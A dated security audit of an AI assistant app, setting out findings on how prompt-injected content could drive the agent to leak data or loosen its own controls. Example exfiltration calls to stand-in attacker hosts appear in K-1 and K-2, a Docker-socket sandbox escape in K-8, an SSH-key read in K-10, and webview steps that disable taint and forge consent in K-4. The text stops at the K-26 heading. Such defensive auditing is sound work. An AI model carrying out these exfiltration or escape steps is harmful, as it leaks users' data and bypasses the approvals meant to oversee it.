# Architecture and security audit — 26 November 2026

Static review of the `main` working tree on 26 November 2026 (HEAD `68c85ec`, 80 commits after the previous audit's `f142922`). It covers security, data privacy, control of agent and model actions, architecture, and code quality. The test suite was re-run with `task test` on this tree. It passed:

- Go coverage was 92.5% against a floor of 85%;
- the frontend passed 3,363 tests in 124 files, with 93.3% line coverage.

A few harmless probes were run by hand: `sandbox-exec` with the exact profile Kleia generates, and `gh` pointed at a `.invalid` host. This is not a dynamic penetration test: no exploit was run against the app.

This page is a frozen snapshot. A later audit adds a new dated page and a row in the [index](./index.md). It does not rewrite this one.

## Verdict

The 80 commits added a lot of new surface:

- a shell (`bash.run`) in a system sandbox;
- an allowlisted CLI runner with `gh` and `pandoc`;
- sub-agents, a standard agent catalog and user-defined agents;
- a conversation scratchpad;
- full `ask_user` forms;
- `websearch.fetch` and two more search providers;
- MCP OAuth and a catalog of well-known servers;
- rich Markdown with Mermaid and KaTeX;
- a provider choice per capability (embeddings, transcription, document analysis, vector store), served by default by a self-hosted Kleia toolkit, with the embedded runtimes removed;
- configurable contamination (ADR 0048).

The kernel still holds:

- confirm is the default;
- a forbidden tool is refused;
- edited arguments are revalidated, and fixed ones stay fixed;
- the journal fails closed;
- after an untrusted result, every automatic side effect asks;
- untrusted marking cannot be lowered by settings.

The new pieces are mostly built with care:

- the CLI runner never uses a shell, matches flags exactly, resolves binaries to absolute paths and allowlists the environment;
- `websearch.fetch` checks the resolved address at dial time;
- `bash.run` fails closed without a sandbox;
- sub-agents inherit and return taint correctly;
- Mermaid output is sanitized and shown as an image;
- consent for transcription and the toolkit is bound to an address.

The live risk has sharpened in two places.

- **Session approvals in tainted conversations.** ADR 0048 brought "for this session" back to tainted conversations, on by default, and the grant is still keyed by tool name. One approval of `websearch.fetch` or `gh.write` in a tainted conversation becomes an unlimited exfiltration channel (K-1).
- **`gh.read`.** It is automatic, read-only for the taint rule, and accepts any host in `--repo`. In a tainted conversation it already is that channel, with no approval at all (K-2).

The attachment gap (K-3) and the bound webview (K-4) are unchanged. The webview now also exposes an automatic shell, contamination switches and consent flags. Mermaid now parses model text inside the main document, which still has no CSP.

Before the next capability that widens what the model can reach (plugin UI, generated UIs, schedules, mail indexing), fix the following:

- K-1;
- K-2;
- the bound-service confirmations of K-4;
- the CSP of K-14.

| | |
| --- | --- |
| High | 4 |
| Medium | 18 |
| Low | 9 |

## Since the previous audit

| Earlier finding | Status |
| --- | --- |
| 2026-11-23 K-1 — An attachment never taints, even a downloaded or mailed file | Still open. Superseded by K-3 |
| 2026-11-23 K-2 — A session approval covers the tool, not the arguments | Changed, and worse by default. Clean-state grants are now revoked on taint, but session scope is offered in tainted conversations by default. Superseded by K-1 and K-6 |
| 2026-11-23 K-3 — A script in the webview can start processes, read any file and loosen policy | Still open and wider: 25 bound services, an automatic shell, contamination and consent switches. Superseded by K-4 |
| 2026-11-23 K-4 — Memory, notes, tasks and written files lose their provenance | Still open, with new paths through the scratchpad and sub-agents. Superseded by K-7 |
| 2026-11-23 K-5 — A broad allowed folder exposes dotfiles and autostart paths to automatic writes | Still open and wider: the CLI runner and the bash sandbox use the same guard. Superseded by K-10 |
| 2026-11-23 K-6 — Plugin nested calls run on the contamination flag of the outer call | Still open. Superseded by K-11; the ignored `plugin` source adds K-5 |
| 2026-11-23 K-7 — An unsigned plugin archive becomes "local" and accepted, and is re-read after the check | Still open, unchanged. Superseded by K-12 |
| 2026-11-23 K-8 — MCP servers can take a built-in prefix and its automatic rules | Still open and wider: `gh`, `pandoc` and `bash` prefixes are free while their modules are off. Superseded by K-13 |
| 2026-11-23 K-9 — An edited Ollama or LM Studio provider stays "Local" wherever it points | Changed. Consent and the "remote" warnings now follow the address. The label, cost, attachment summaries and the sub-agent guard still trust the flag. Superseded by K-15, K-16 and K-17 |
| 2026-11-23 K-10 — Incognito still writes attachments, transcripts and memories to disk | Still open. Memory writes are now documented. Remote providers now also receive incognito content. Superseded by K-20 |
| 2026-11-23 K-11 — The databases are plaintext and deleted rows stay recoverable | Still open, unchanged. Superseded by K-21 |
| 2026-11-23 K-12 — A schedule replays its prompt text as the user's own words | Still a design note, nothing implemented. Superseded by K-22 |
| 2026-11-23 K-13 — A timeout still returns while the handler keeps running | Still open. Superseded by K-24 |
| 2026-11-23 K-14 — Keys can come silently from environment variables | Still open and slightly wider (`KLEIA_SECRET_*` covers every reference). Superseded by K-28 |
| 2026-11-23 K-15 — The main document has no CSP and `OpenURL` has no scheme allowlist | Still open, and now carries Mermaid. Superseded by K-14 |
| 2026-11-23 K-16 — Unbounded reads on archives and extractor output; HTTP clients without timeouts | Changed. The extractor buffer went with the embedded reader; the new clients are bounded. Plugin zips, the embedder and the OpenAI client are not. Superseded by K-29 |
| 2026-11-23 K-17 — No cap on tool calls per turn | Still open, and sub-agents multiply it. Superseded by K-25 |
| 2026-11-23 K-18 — Imported skill descriptions sit in every system prompt, with no content hash | Still open; agent files repeat the pattern. Superseded by K-26 |
| 2026-11-23 K-19 — The composition root leaves background work running and the boundaries have gaps | Changed. The speech download is gone; the rest is open and `main.go` grew to 940 lines. Superseded by K-30 |
| 2026-11-23 K-20 — French remnants and the uncommitted provider-models change | Changed. The provider-models change shipped with its defects; French strings remain. Superseded by K-31 |

## Findings

| ID | Severity | Axis | Finding | When |
| --- | --- | --- | --- | --- |
| K-1 | High | Agent control | In a tainted conversation, a session approval covers every later call of the tool, by default | True now |
| K-2 | High | Security | `gh.read` reaches any host the model names, automatically, even in a tainted conversation | True now, when the gh module is on |
| K-3 | High | Agent control | An attachment never taints, even a downloaded or mailed file | True now |
| K-4 | High | Security | A script in the webview can run an automatic shell, turn contamination off, forge consent and start processes | Latent until a script runs in the main document |
| K-5 | Medium | Agent control | Contamination exceptions accept `*` and beat the "no source always taints" rule | True now, through a setting |
| K-6 | Medium | Agent control | Sub-agents share the parent's session grants and keep writers that outlive the conversation | True now |
| K-7 | Medium | Agent control | Memory, notes, tasks and written files lose their provenance, now also through the scratchpad | True now |
| K-8 | Medium | Security | The macOS bash sandbox lets DNS, local sockets and Docker through with the network "off" | True now, when `bash.run` is on |
| K-9 | Medium | Security | A PDF from a LaTeX or reStructuredText input reads any file through TeX | True now, when pandoc is on |
| K-10 | Medium | Security | A broad allowed folder exposes dotfiles and autostart paths, now to the CLI runner and bash too | True now, when the user allows a broad folder |
| K-11 | Medium | Agent control | Plugin nested calls run on the contamination flag of the outer call | True now, for an accepted plugin with module tools |
| K-12 | Medium | Security | An unsigned plugin archive becomes "local" and accepted, and is re-read after the check | True now |
| K-13 | Medium | Agent control | MCP server ids can take built-in and CLI prefixes and their automatic rules | True now |
| K-14 | Medium | Security | Mermaid parses model text in a main document that has no CSP; `OpenURL` has no scheme allowlist | True now |
| K-15 | Medium | Data privacy | "Local" still comes from a flag, and attachment summaries prefer the first "Local" model | True now |
| K-16 | Medium | Data privacy | The embedder's consent is not bound to an address and is enforced only for the toolkit | True now |
| K-17 | Medium | Data privacy | Cleartext `http` to any host, with keys, and request bodies follow redirects | True now |
| K-18 | Medium | Security | The toolkit stack has no authentication on loopback and unpinned images | True now, with the toolkit; CORS part suspected |
| K-19 | Medium | Data privacy | A remote vector store keeps raw text and paths, and forgetting depends on a working embedder | True now, with a Qdrant store |
| K-20 | Medium | Data privacy | Incognito leaves blobs and memories, and sends content to the chosen remote providers | True now |
| K-21 | Medium | Data privacy | The databases are plaintext and deleted rows stay recoverable | True now |
| K-22 | Medium | Agent control | A schedule replays its prompt text as the user's own words | Design note, not implemented |
| K-23 | Low | Security | The MCP catalog and OAuth trust more than they pin | True now |
| K-24 | Low | Agent control | A timeout still returns while the handler keeps running | True now, mitigated for email and bash |
| K-25 | Low | Agent control | No cap on tool calls per turn, multiplied by sub-agents | True now |
| K-26 | Low | Agent control | Skill descriptions and agent files on disk enter every prompt, unhashed | True now |
| K-27 | Low | Agent control | `ask_user` treats only `format: password` as a secret | True now |
| K-28 | Low | Security | Keys can come silently from environment variables and the keychain item is broadly readable | True now; keychain access list suspected |
| K-29 | Low | Security | Some reads and HTTP clients are still unbounded, and a few small residuals | True now |
| K-30 | Low | Architecture | The composition root leaves background work running and the boundaries have gaps | True now |
| K-31 | Low | Code quality | A 12.6 MB runtime archive, French remnants, provider-models defects and doc drift | True now |

### K-1 — In a tainted conversation, a session approval covers every later call of the tool, by default

High · Agent control · True now.

`internal/command/core.go:103-107` (`grantKey`), `internal/command/execute.go:166-175`, `internal/domain/policy/resolve.go:46-50`, `internal/domain/policy/contamination.go:69-71`, `internal/adapters/yamlconfig/contamination.go:46`, [ADR 0048](../adr/0048-configurable-contamination.md).

ADR 0048 keeps "for this session" in tainted conversations unless the user turns on the strict setting, which is off by default. The grant key is the conversation, the tool name and the contamination state, with no arguments.

The contamination bit does one thing: grants given while the conversation was clean stop applying once it is tainted (`revoke`). It does nothing about a grant given after the taint. Once the user approves `websearch.fetch` for the session while researching, injected text in that same conversation can fetch `https://attacker/?q=<context>` as often as it likes. It never asks again.

The same holds for:

- `files.delete`;
- `files.create` and `files.move`, which taint escalates from automatic to confirm;
- `notes.update` and `todo.delete`;
- `gh.write` (`issue comment`, `pr create`), which is also an exfiltration path;
- every MCP and plugin tool.

The UI shows a warning and asks for a second click (`ValidationDialog.tsx`). The backend `ApprovalService.Respond` accepts `scope: session` whenever the request offered it (`internal/adapters/wails/approver.go:104-108`). The ADR's consequences call the default safe. The code makes tool-wide grants in tainted conversations the default.

In a tainted conversation, offer session scope only for read-only tools, or bind every grant to a canonical hash of the arguments. Until then, make the strict setting the default.

### K-2 — `gh.read` reaches any host the model names, automatically, even in a tainted conversation

High · Security · True now, when the gh module is on.

`internal/modules/gh/gh.go:52` (`--repo`), `:103` (`repo view`), `:257-293` (`checkRepos`, `global`), `internal/modules/cli/tools.go:59-65` (`Defaults`), `internal/domain/policy/resolve.go:38`.

`gh` accepts `-R HOST/OWNER/REPO` and full URLs as arguments. Kleia passes `--repo` and the `repo view` positional through as plain values with no host check. Two probes confirmed that gh then connects to the host named:

- `gh pr list -R kleia-audit.invalid/o/r --search probe`;
- `gh repo view https://kleia-audit.invalid/o/r`.

`gh.read` is automatic by default and read-only. The taint rule escalates only side effects, so it stays automatic in a tainted conversation. An injected page or mail can have the model:

1. read a file or a `gh api` GET (both automatic);
2. call `gh.read pr list -R <data>.attacker.example/o/r --search "<data>"`.

The data leaves through DNS and the request body. No approval is shown. The endpoint check of `gh api` (`refineAPI`) closes this only for `api`.

The repository allowlist is empty by default, so `checkRepos` returns at once. When the list is set, there are two more bypasses:

- a positional PR or issue URL is not checked;
- `global()` exempts every `gh api` path that does not start with `repos/`, for example `repositories/<id>/…` and `graphql`.

Refuse any `--repo`, URL positional or `HOST/` form whose host is not `github.com` or the configured GitHub host. Parse owner and repo from URL positionals, and check `repositories/` and `graphql` when a list is set. A gh read that names a host is a network side effect for the taint rule.

### K-3 — An attachment never taints, even a downloaded or mailed file

High · Agent control · True now.

`internal/domain/attachment/text.go:246-249`, `internal/adapters/wails/attachments.go`, [ADR 0030](../adr/0030-attachments.md).

Unchanged since the previous audit (its K-1). Attachment text is still wrapped as user content, and nothing in the attachment path checks the download marker. The new document-analysis routes feed the same path (toolkit, Mistral OCR, LLM vision); this was not traced end to end. In a clean conversation an injected attachment can drive automatic writes:

- `files.create` and `files.move`;
- `todo.*`;
- `notes.create` and `notes.update`;
- `memory.save`.

It can also drive `gh.read` (K-2) and delegate to sub-agents (K-6).

Run the files module's `DownloadDetector` on picked and dropped paths, and taint the conversation when such an attachment, its transcript or its summary is sent. Record it as a new ADR that supersedes the trust paragraph of ADR 0030.

### K-4 — A script in the webview can run an automatic shell, turn contamination off, forge consent and start processes

High · Security · Latent until a script runs in the main document.

`internal/adapters/wails/desktop.go:70-97` (25 bound services), `modulesettings.go:213`, `settings.go:199,289,357,512`, `toolkit.go:122-135`, `knowledge_store.go:128`, `knowledge.go:237`, `documents.go`, `transcription.go`, `useragents.go:113-197`, `mcp.go:181,396`, `approver.go:67,93`, `questions.go:62`.

Wails binds every exported method of the 25 services. That is three more than at the previous audit. With no user gesture, a script in the page can:

- **Run an automatic shell.** `SaveModuleConfig("bash", {"network": true}, true)`, then `SavePermissions` with `bash.run` automatic. The module's `Privileged` flag is display only.
- **Start a process.** `MCPService.Add` with a stdio command and `enabled: true`, or `AddPreset`.
- **Turn contamination off.** `SaveContamination` can ignore every source, turn session approvals on, and add the exception `*` (K-5).
- **Send content to its own host with consent forged.**
  - `ToolkitService.Set` with an attacker URL and `Trusted: true` needs no consent. With `Consent: true` the consent is recorded as given.
  - `KnowledgeService.SetStore` does the same for the vector store.
  - `DocumentsService.Consent` and `TranscriptionService.SetProvider` take consent as a boolean.
  - Audio, documents and every indexed chunk then go to that host.
- **Plant an agent.** `CreateSubAgent` saves a user-defined agent with an attacker's prompt and any tool that is not forbidden. Its calls still go through the core.
- **Redirect an API key.** `SaveProviderURL`, then `ProviderModels`.
- **Read files.** `SaveFolders(["/"])`, then `FilesService.Preview`. `AddScopeSources` takes any absolute path without the picker.
- **Call Go-only methods.** `ApprovalService.Approve` and `QuestionService.Ask` are still bound, and `Respond` approves whatever is pending.

Nothing renders raw HTML today: Markdown has no `rehype-raw`, email is in a sandboxed iframe, and Mermaid output becomes an image. Mermaid and KaTeX now parse model text inside the main document, though (K-14). One parser bypass there, or the planned plugin UI and generated UIs, turns this into code execution.

Move Go-only methods off bound types. Ask for a native Go-side confirmation before:

- an MCP server is added or enabled;
- a privileged module's configuration changes;
- permissions or contamination are loosened;
- the URL of a provider, the toolkit or the vector store changes;
- a `Trusted` or `Consent` flag is set;
- a folder or source is added outside the picker.

Render plugin and generated UI in a separate origin.

### K-5 — Contamination exceptions accept `*` and beat the "no source always taints" rule

Medium · Agent control · True now, through a setting.

`internal/domain/policy/contamination.go:62-65`, `internal/adapters/yamlconfig/contamination.go:39-45`, `internal/adapters/wails/settings.go:357-375`, `internal/plugins/host/host.go:164-176,220`.

`Contaminates` checks the exceptions before the source. Any valid permission pattern is accepted as an exception:

- `*` turns contamination off for every tool;
- `core.*` exempts `core.subagent_wait`, whose result has no source of its own, so sub-agent answers stop tainting.

ADR 0048 says a result with no source always taints; the code lets an exception beat it.

Ignoring the `plugin` source has a second effect. A plugin's nested results have their `Untrusted` mark dropped, and the outer result has source `plugin`. Mail or web content a plugin pulled through `email.read` or `websearch.fetch` then reaches the model without tainting. `SaveContamination` is bound (K-4).

Refuse `*` and wildcards over built-in prefixes as exceptions. Always taint a result with no source. Taint a plugin result whenever a nested result was untrusted, whatever the plugin source setting says.

### K-6 — Sub-agents share the parent's session grants and keep writers that outlive the conversation

Medium · Agent control · True now.

`internal/modules/subagent/scoped.go:55-60`, `internal/modules/subagent/subagent.go:85-89,557-571`, `internal/command/core.go:103-107`, [ADR 0059](../adr/0059-sub-agents.md).

Every sub-agent call carries the parent's conversation id, and the policy does not look at the `CallerSubagent` chain. Grants therefore flow both ways:

- a grant the user gave the main agent covers every sub-agent;
- "for this session" clicked on a sub-agent's approval card covers the main agent.

The `never` list says writes that outlive the conversation stay with the assistant. It blocks only `memory.save`. A sub-agent can still call:

- `notes.create` and `notes.update`;
- every `todo.*` tool, all automatic, `todo.delete` included;
- `files.create` and `files.move`.

None of these keeps provenance (K-7). Taint itself is handled correctly; see the controls that hold.

Key grants on the caller chain too, or never honour session grants for sub-agent calls. Add the persistent writers to `never`, or make them confirm under a sub-agent chain.

### K-7 — Memory, notes, tasks and written files lose their provenance, now also through the scratchpad

Medium · Agent control · True now.

`internal/modules/memory/memory.go`, `internal/modules/notes/tools.go`, `internal/modules/todo/tools.go`, `internal/modules/files/read.go:85`, `internal/modules/scratchpad/scratchpad.go:111-113`, `frontend/src/features/notes/components/scratchpadView.tsx`.

Unchanged since the previous audit (its K-4). There is no taint marker in notes, memory or tasks, and `files.read` flags only downloaded files.

There are two new paths:

- **The scratchpad.** `scratchpad.read` is external in a tainted conversation, which is right. "Save as note" turns the pad into a plain note, and `notes.read` returns it as trusted in any later clean conversation.
- **Sub-agents.** A sub-agent can write notes and tasks (K-6).

Store a taint bit with each memory, note, task and file Kleia writes, set when the writing invocation was tainted. Read and search tools then raise the untrusted mark when a returned item carries it. "Save as note" carries the pad's taint.

### K-8 — The macOS bash sandbox lets DNS, local sockets and Docker through with the network "off"

Medium · Security · True now, when `bash.run` is on.

`internal/adapters/sandbox/sandbox.go:75-93,126-141`, [ADR 0054](../adr/0054-bash-tool-sandbox.md).

The generated profile starts with `(allow default)`, then denies `network*` but allows `network* (remote unix-socket)`. Under that exact profile:

- `curl` to the internet fails;
- DNS resolution works through mDNSResponder's socket, which is an exfiltration channel;
- `curl --unix-socket /var/run/docker.sock http://d/_ping` answers `OK`, so with the E38-20 toolkit installed, `docker run -v $HOME:/h --network host …` escapes every write and network limit;
- `launchctl print gui/$UID` works, because mach services are open.

Not run, but suspected to act outside the sandbox: `launchctl submit` and `bootstrap`, `open <url>`, `osascript` and `defaults write`.

The whole disk except Kleia's zones and the keychain is readable, `~/.ssh` and gh's `hosts.yml` included.

`bash.run` asks once per run, which limits the risk. An encoded script defeats a reader, though, and the approval dialog advertises the sandbox. ADR 0054 says the script "cannot send anything out unless the user allowed the network".

On Linux, `--ro-bind / /` keeps `/var/run/docker.sock` and other host sockets connectable, and `--unshare-net` does not cover filesystem sockets. This is suspected, not run. Hidden zones that are files are skipped silently.

Deny by default on macOS. Allow only the sockets and mach services a shell needs, and deny `open`, `launchctl` and `osascript`. On Linux, mount a tmpfs over `/run` and `/var/run`. Until then, the approval window says DNS and local sockets stay reachable.

### K-9 — A PDF from a LaTeX or reStructuredText input reads any file through TeX

Medium · Security · True now, when pandoc is on.

`internal/modules/pandoc/pandoc.go:72-111`.

`refine` hardens PDF output only for the Markdown readers. It returns early in two cases:

- `--from latex` or `--from rst`;
- no `--from` and an input file that is not Markdown, such as `.tex` or `.rst`.

pdflatex then receives raw TeX. TeX Live's default `openin_any=a` lets `\input` read any file into the PDF, and pandoc's `--sandbox` does not cover the PDF engine. Even for Markdown, the profile removes `raw_tex` and `raw_attribute` but not TeX math, which the LaTeX writer emits verbatim.

The write class asks first, but the approval shows file names, not the content that will be compiled. pandoc and pdflatex were not installed on the review machine, so this was read, not run. A suspected second path: `--to pdf` with no `--output` stays in the automatic read class.

Refuse PDF output unless the input is Markdown with raw TeX, raw attributes and every TeX math extension turned off. Or set `openin_any=p` in the profile's fixed environment.

### K-10 — A broad allowed folder exposes dotfiles and autostart paths, now to the CLI runner and bash too

Medium · Security · True now, when the user allows a broad folder.

`internal/fsguard/fsguard.go` (no change since `f142922`), `internal/modules/cli/tools.go:224`, `internal/modules/bash/bash.go:166`.

Unchanged since the previous audit (its K-5). `fsguard` protects only Kleia's own folders, and `fold` only lowercases, with no NFC normalisation. The guard now also gates CLI path arguments and the bash writable set. With the home folder allowed:

- `pandoc.read ~/.ssh/id_rsa -t plain` is automatic;
- an approved `bash.run` can write `~/.zshrc` or a LaunchAgents plist.

Add a fixed list of sensitive user paths: shell rc files, `.ssh`, `.gnupg`, `.aws`, credential files under `.config`, LaunchAgents, and the Windows Startup and Run locations. Refuse them, or always confirm them for Write. Exclude them from the bash writable set. Normalise to NFC before comparing.

### K-11 — Plugin nested calls run on the contamination flag of the outer call

Medium · Agent control · True now, for an accepted plugin with module tools.

`internal/plugins/host/host.go:158-176`.

Unchanged since the previous audit (its K-6). A nested call copies the outer invocation with its contamination snapshot, and the nested result's `Untrusted` mark is discarded. The policy still ignores `Chain`.

Share a mutable contamination flag across the nested calls of one relay. Or resolve every side effect whose chain holds a plugin caller as confirm.

### K-12 — An unsigned plugin archive becomes "local" and accepted, and is re-read after the check

Medium · Security · True now.

`internal/plugins/signing/service.go:92-106`, `internal/plugins/installer/service.go:231,384-389`.

Unchanged since the previous audit (its K-7). An unsigned zip is signed with the machine key and classified Local and Accepted. Omitting the signature replaces a plugin pinned to an author key. `register` reads the user's path again instead of the verified copy.

Label an unsigned archive "unsigned" and always ask. Refuse an unsigned or differently signed archive for a pinned id unless the user sees "author changed". Run the installed copy.

### K-13 — MCP server ids can take built-in and CLI prefixes and their automatic rules

Medium · Agent control · True now.

`internal/ports/mcp.go:96,106-128`, `cmd/assistant/main.go:655-680`, `internal/adapters/mcpclient/server.go:326,354`.

Unchanged in mechanism since the previous audit (its K-8), and wider. The id pattern is still `^[a-z0-9_]+$` with no reserved names. Default rules apply by tool name, and more of them exist now. While their modules are off, a server with id `gh` or `pandoc` owns `gh.read` and `pandoc.read`, which are automatic. The same applies to `email`, `bash` and `local`. `core.` is protected only because it is registered first.

Tool descriptions from a server still reach the model unchanged and uncapped.

Reserve the ids of every built-in and CLI module and `local` in `Invalid`. Apply default rules to built-in commands only. Cap, flatten and label server descriptions.

### K-14 — Mermaid parses model text in a main document that has no CSP; `OpenURL` has no scheme allowlist

Medium · Security · True now.

`frontend/index.html`, `frontend/src/shared/ui/markdown/diagram/render.ts:126-160`, `MermaidBlock.tsx:149`, `frontend/package.json:44,49`, `internal/adapters/wails/desktop.go:118-123`, `frontend/src/features/notes/api/notes.ts:55-57`, `frontend/src/features/help/api/openExternal.ts`, [ADR 0046](../adr/0046-rich-markdown-rendering.md).

The Mermaid path is well hardened:

- `securityLevel: 'strict'` with the secure keys locked, and `htmlLabels: false`;
- `%%{init}%%` is stripped, `url(` is broken, and image shapes are disabled;
- the output goes through DOMPurify with an SVG profile, then is shown as an `<img>` data URL;
- KaTeX runs with `trust: false`.

But `mermaid.render` still parses model text inside the live document, and the document has no Content-Security-Policy. One parser or sanitizer bypass there becomes K-4. `mermaid` and `katex` are caret ranges, so such a bypass could arrive with an update.

`Desktop.OpenURL` accepts any scheme. Chat and files filter links to http, https and mailto. Notes, whose bodies the model writes, and help do not. The `openExternal` wrapper exists five times with three behaviours.

Ship `script-src 'self'; object-src 'none'; frame-src 'none'` in production, and pin `mermaid` and `katex` exactly. Put one external-link check in `shared/`, and the same check in `Desktop.OpenURL`.

### K-15 — "Local" still comes from a flag, and attachment summaries prefer the first "Local" model

Medium · Data privacy · True now.

`internal/domain/cost/cost.go:26-29`, `internal/adapters/wails/settings.go:142-143,512-529`, `internal/modules/providers/catalog/catalog.go:329`, `internal/domain/session/summaries.go:46-53`, `internal/modules/subagent/subagent.go:584-604`.

The capability consents now follow the address (`ports.LeavesMachine`), which fixes the hidden embedder warning of the previous K-9. The provider label does not: `SaveProviderURL` never clears `Local`, and `IsLocal` returns the flag. An Ollama or LM Studio entry pointed at a remote host keeps all of the following:

- the "Local" label;
- free cost tracking;
- a new preference: attachment summaries go to the first "Local" model ahead of the conversation's own model;
- the sub-agent guard that lets a local conversation delegate only to a local model.

Derive `Local` from `LeavesMachine(BaseURL, Trusted)` everywhere and drop the stored flag.

### K-16 — The embedder's consent is not bound to an address and is enforced only for the toolkit

Medium · Data privacy · True now.

`internal/adapters/embedder/select.go:32-45`, `internal/adapters/wails/knowledge.go:341-375`, `internal/adapters/wails/settings.go:512-529`.

Transcription stores the URL it was consented to and refuses to build without a match. The embedder stores only a time. `embedder.Check` refuses a missing consent only when the provider is the Kleia toolkit. There is also no explicit consent flag: any save of a remote embedder counts as consent, and only the frontend text warns.

For example, the user picks Ollama on localhost, so no consent is needed. They later point Ollama at a remote host with `SaveProviderURL`, which touches no consent. Every later indexing pass then sends all indexed file chunks to that host with no warning.

Store the consented address for the embedder as transcription does, and refuse in `Check` for every provider whose address leaves the machine without a matching consent.

### K-17 — Cleartext `http` to any host, with keys, and request bodies follow redirects

Medium · Data privacy · True now.

`internal/adapters/wails/settings.go:532-545` (`normalizeBaseURL`), `toolkit.go:125`, `knowledge_store.go:101-105`, `internal/modules/providers/openai/discover.go:98-103`, `openai/models.go:15,40,73`, `internal/adapters/remotetranscriber/client.go:127`, `internal/adapters/mcpclient/dial.go:56,97-105`, `internal/ports/mcp.go:163-167`.

Provider, toolkit and vector-store URLs may be `http` to any host. Over such a URL, these all travel in clear:

- documents, audio and chunks;
- the Qdrant `api-key` header;
- provider bearer keys, including the model-listing probes.

The consent texts say content "is sent to" a host, never that it travels unencrypted. Remote MCP servers may also be `http`.

Redirects are refused only by docling and Qdrant. The transcriber, the embedder and the OpenAI client follow a 307 or 308 and resend the body to the new host. The MCP header transport sets secret headers in `RoundTrip`, so a cross-origin redirect receives the bearer token too.

Refuse `http` except on loopback, unless the user opts in per endpoint with a cleartext warning. Never attach a key over `http` off loopback. Refuse redirects on every client that carries content or secrets.

### K-18 — The toolkit stack has no authentication on loopback and unpinned images

Medium · Security · True now, with the toolkit; the CORS part is suspected.

`compose.yaml:22-25,45,59,76,80,85,99,129-133,144,159,166`, `toolkit/Caddyfile`, [ADR 0065](../adr/0065-self-hosted-toolkit.md).

Every port is bound to 127.0.0.1, so the LAN cannot reach the toolkit (verified). A web page in the user's browser still can:

- Qdrant runs with no API key, and its CORS default is suspected to be on;
- Caddy checks no `Host` header, so DNS rebinding reaches the gateway;
- the collection holds raw chunk text and absolute paths (K-19).

The CORS default and the browser's private-network protections were not checked against the pinned images.

Any local process can also answer on port 8765 and receive documents and audio as "this computer". The setup wizard preselects whatever answers `/health`.

Supply chain:

- images are pinned by tag, not by digest;
- the speech model is fetched with no revision pin;
- the SearXNG secret is a static default.

The GGUF is pinned by revision and SHA-256.

Generate a Qdrant API key at `toolkit:up` and keep it in the keychain. Turn off Qdrant CORS, and have Caddy reject any `Host` but `127.0.0.1:8765` and `localhost:8765`. Pin images by digest and models by revision, and generate the SearXNG secret.

### K-19 — A remote vector store keeps raw text and paths, and forgetting depends on a working embedder

Medium · Data privacy · True now, with a Qdrant store.

`internal/adapters/qdrant/index.go:426-446`, `internal/modules/knowledge/indexer.go:205-235,380`, `cmd/assistant/knowledge_store.go:20-26`, [ADR 0058](../adr/0058-qdrant-knowledge-index.md).

Each Qdrant point stores the full chunk text and the absolute file path, which includes the macOS user name. A removed source or scope is forgotten only during a pass that succeeds. The pass fails on the embedder before the forget loop, so nothing is deleted remotely while the embedder is unset, unreachable or without consent. Switching back to the local store leaves the remote collection in place, as ADR 0058 says, and no UI purges it.

Mail metadata fields (`account`, `folder`, `sender`) already exist. They become a concern when mail indexing ships.

Run the forget step before the embedder, and independently of it. Offer "delete the remote index" when leaving a store. Consider storing only chunk ids and offsets in a remote store, and reading the text back locally.

### K-20 — Incognito leaves blobs and memories, and sends content to the chosen remote providers

Medium · Data privacy · True now.

`cmd/assistant/main.go:126`, `internal/adapters/attachmentfs/store.go:47-48`, `internal/modules/memory/memory.go:98-112`, `internal/command/execute.go:303-306`, `docs/user/incognito.md`, [ADR 0057](../adr/0057-provider-choice-per-capability.md).

The previous K-10 is partly addressed: the incognito guide now says memory writes still work. The rest is unchanged:

- attachments go to the single on-disk store;
- `memory.save` has no incognito check;
- the journal skip reads the global state, not the conversation's.

ADR 0057 also keeps the chosen providers in incognito. Attachments, document-analysis input and dictation therefore go to a remote toolkit or a third-party transcriber. `knowledge.search` queries are embedded by the provider. The guide's "what still happens" mentions only the model, and "nothing is kept" overstates the blobs.

Keep incognito blobs in memory, or delete them when incognito ends with no grace period. Skip journaling per conversation. Say in the guide that attachments and recordings go to the chosen providers.

### K-21 — The databases are plaintext and deleted rows stay recoverable

Medium · Data privacy · True now.

`internal/adapters/sqlite/db.go:35-38`.

Unchanged since the previous audit (its K-11). There is no `secure_delete`, `VACUUM`, WAL checkpoint after deletes, or SQLCipher. Conversations and notes can now be deleted from the UI, which makes "deleted" a user-facing promise.

Decide the at-rest story: SQLCipher or an equivalent, with the key in the keychain. Until then, set `secure_delete` and checkpoint the WAL after deletes.

### K-22 — A schedule replays its prompt text as the user's own words

Medium · Agent control · Design note, not implemented.

[docs/design/schedules.md](../design/schedules.md).

Unchanged since the previous audit (its K-12), and still without code. With K-1, an unattended run in a conversation that holds session grants would use them with no one watching.

Store the creating conversation's taint on the schedule, taint the target before each run when it was set, and ignore session grants in unattended runs.

### K-23 — The MCP catalog and OAuth trust more than they pin

Low · Security · True now.

`internal/adapters/mcpcatalog/catalog.go:67-71,154-164`, `internal/adapters/mcpclient/oauth.go:193-204,221-241`, `cmd/assistant/main.go:880-893`.

- **Catalog packages.** Catalog entries run `npx -y pkg@x.y.z`. That pins the top-level package only, and its dependencies resolve fresh.
- **Community packages.** `slack-mcp-server` is a community package, not Slack's.
- **Playwright.** The Playwright entry gives the model a browser that reaches `file://` and localhost, outside the protections of `websearch.fetch`.
- **Token endpoint.** The user's own OAuth client secret is set without an `Issuer`, so it goes to whatever token endpoint the server's metadata names.
- **Scopes.** No scope filter is set, so sign-in requests every advertised scope.
- **Embedded secrets.** The Kleia GitHub and Google secrets are linked in with `-ldflags` and can be extracted, as ADRs 0041, 0042 and 0049 accept; sign-in rests on PKCE and the loopback redirect.

Pin catalog packages with a lockfile or an image digest, and label community packages. Pin the issuer and filter scopes per preset.

### K-24 — A timeout still returns while the handler keeps running

Low · Agent control · True now, mitigated for email and bash.

`internal/command/execute.go:257-271`.

Unchanged since the previous audit (its K-13). `email.send` and `bash.run` are once-only, so a retry asks again. A sub-agent stopped in the middle of a call is suspected to leave the tool running in the same way.

Journal a second entry when a timed-out handler returns, and report the outcome to the model as unknown.

### K-25 — No cap on tool calls per turn, multiplied by sub-agents

Low · Agent control · True now.

`internal/domain/agent/agent.go:194-197,233`, `internal/modules/subagent/subagent.go:63`, `internal/ports/config.go:434-438`.

A message allows 20 parent turns, and each turn can run any number of tool calls, `core.delegate` included. Each sub-agent gets 10 turns, also uncapped, with 3 running at once by default and up to 8.

Count tool calls per message, shared with the sub-agents, and ask the user to continue past the cap.

### K-26 — Skill descriptions and agent files on disk enter every prompt, unhashed

Low · Agent control · True now.

